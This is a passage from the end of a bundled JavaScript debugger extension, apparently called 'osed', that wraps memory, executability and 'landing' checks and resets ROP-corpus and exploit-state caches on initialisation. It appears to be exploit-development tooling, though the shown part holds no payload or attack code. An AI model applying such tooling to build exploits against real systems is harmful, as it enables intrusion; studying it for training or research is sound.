      const address = analysisAddress(value);
      return address <= BigInt(Number.MAX_SAFE_INTEGER) ? Number(address) : `0x${address.toString(16)}`;
    };
    api.memory = (address) => {
      invoke("memory", [commandAddress(address)]);
      return lastResult == null ? void 0 : lastResult.findings[0];
    };
    api.can_execute = (address) => {
      var _a;
      const evidence = api.memory(address);
      return (_a = evidence == null ? void 0 : evidence.executable) != null ? _a : null;
    };
    api.landing = (address) => {
      invoke("landing", address === void 0 ? [] : [commandAddress(address)]);
      const evidence = lastResult == null ? void 0 : lastResult.findings[0];
      return evidence ? toDxResult("Landing Evidence", landingDxRows(evidence)) : void 0;
    };
    api.math = (...args) => {
      invoke("math", args);
      return lastResult == null ? void 0 : lastResult.findings[0];
    };
    return api;
  }
  function initialize() {
    currentRopCorpus = void 0;
    cachedExploitState = void 0;
    invalidateCorpusPlans();
    resetCorpusModules();
    proofSessionStore = new ProofSessionStore();
    lastGeneratedProofInput = void 0;
    registry.setReloader(() => {
      currentRopCorpus = void 0;
      cachedExploitState = void 0;
      invalidateCorpusPlans();
      resetCorpusModules();
      proofSessionStore = new ProofSessionStore();
      lastGeneratedProofInput = void 0;
      registerAll();
      osed = bindApi();
      publishOsed();
    });
    registerAll();
    osed = bindApi();
    publishOsed();
  }
  function initializeScript() {
    const registrations = [];
    const hostAny = host;
    if (hostAny.apiVersionSupport) {
      registrations.push(new hostAny.apiVersionSupport(1, 7));
    }
    initialize();
    if (hostAny.functionAlias) {
      try {
        registrations.push(new hostAny.functionAlias(() => osed, "osed"));
      } catch (error2) {
        const message = error2 instanceof Error ? error2.message : String(error2);
        const globalObject = getGlobalObject();
        if (globalObject) {
          globalObject.osed = osed;
        }
        if (typeof host !== "undefined" && host.diagnostics && typeof host.diagnostics.debugLog === "function") {
          host.diagnostics.debugLog(`osed: functionAlias registration failed, using global object fallback: ${message}
`);
        }
      }
    }
    if (typeof host !== "undefined" && host.diagnostics && typeof host.diagnostics.debugLog === "function") {
      const version = getVersionInfo();
      const dirty = version.gitDirty ? "dirty" : "clean";
      host.diagnostics.debugLog(
        `[+] osed loaded: v${version.version} (${version.gitCommit}, ${dirty}, built ${version.buildTime})
`
      );
    }
    return registrations;
  }
  return __toCommonJS(index_exports);
})();
var __osed_global = (typeof globalThis !== 'undefined') ? globalThis : (typeof self !== 'undefined' ? self : (typeof this !== 'undefined' ? this : undefined));
if (__osed_global && __osed_global.osed_bundle && __osed_global.osed_bundle.initializeScript) { __osed_global.initializeScript = __osed_global.osed_bundle.initializeScript; }
